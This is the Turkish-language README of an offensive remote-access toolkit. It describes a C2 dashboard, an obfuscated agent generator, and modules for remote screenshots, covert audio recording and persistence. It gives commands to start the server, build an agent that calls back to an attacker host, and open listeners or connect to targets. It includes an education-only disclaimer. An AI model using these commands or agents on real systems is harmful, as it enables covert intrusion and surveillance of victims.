# ZencefilNet

**ZencefilNet** — Ofansif siber güvenlik aracı. Ağ iletişimi, uzaktan erişim, payload üretimi ve C2 (Command & Control) web arayüzü içerir.

> ⚠️ Bu araç yalnızca **eğitim ve yetkili güvenlik testleri** amacıyla geliştirilmiştir.

---

## 🔧 Kurulum

```bash
git clone https://github.com/zencefilefendi/ZencefilNet.git
cd ZencefilNet
pip3 install -r requirements.txt
```

## 🧩 Bileşenler

| Dosya | Açıklama |
|-------|----------|
| `znet.py` | Ana ağ aracı — dinleme, bağlanma, komut çalıştırma, dosya yükleme |
| `zweb.py` | C2 web sunucusu — Pastel/Nord temalı dashboard (Flask + SocketIO) |
| `zfactory.py` | Payload üretici — XOR şifreli, obfuscated agent oluşturur |
| `master_test.py` | Otomatik test scripti — tüm sistemi başlatıp doğrular |
| `screenshot_module.py` | Ghost Protocol — uzaktan ekran görüntüsü modülü |
| `ghost_audio.py` | Ghost Protocol — uzaktan ses kaydı modülü |
| `persistence_module.py` | Ghost Protocol — kalıcılık modülü |

## 🚀 Hızlı Başlangıç

### Otomatik Test (Tüm Sistem)
```bash
python3 master_test.py
```
Bu komut sırasıyla:
1. Sunucuyu başlatır (port 5000)
2. Agent payload üretir
3. Agent'ı deploy eder
4. Komutları gönderir (whoami, ls, ghost modülleri)
5. Dashboard'u açık tutar → http://localhost:5000

### Manuel Kullanım

**Sunucu başlat:**
```bash
python3 zweb.py
```

**Agent üret:**
```bash
python3 zfactory.py --lhost <IP> --lport 4444 --out agent.py --secure
```

**Ağ aracı (znet.py):**
```bash
# Dinleme modu
python3 znet.py -t 0.0.0.0 -p 4444 -l -c

# Bağlantı modu
python3 znet.py -t <HEDEF_IP> -p 4444
```

## 🎨 Dashboard

Web arayüzü **Nord/Pastel** tema ile tasarlanmıştır:
- **Terminal** — Gerçek zamanlı komut yürütme
- **Geolocation** — Harita görünümü
- **Ghost Protocol** — SPY (ekran), EAR (ses), FIX (kalıcılık) modülleri
- **XOR-128** şifreleme ile güvenli iletişim

## 📁 Proje Yapısı

```
ZencefilNet/
├── znet.py                 # Ana ağ aracı
├── zweb.py                 # C2 web sunucusu
├── zfactory.py             # Payload fabrikası
├── master_test.py          # Otomatik test
├── screenshot_module.py    # Ekran görüntüsü modülü
├── ghost_audio.py          # Ses kaydı modülü
├── persistence_module.py   # Kalıcılık modülü
├── templates/
│   └── index.html          # Dashboard arayüzü (Nord tema)
└── requirements.txt
```

## 📜 Lisans

MIT License

## 👤 Geliştirici

**Zencefil Efendi** — Ofansif Siber Güvenlik Uzmanı
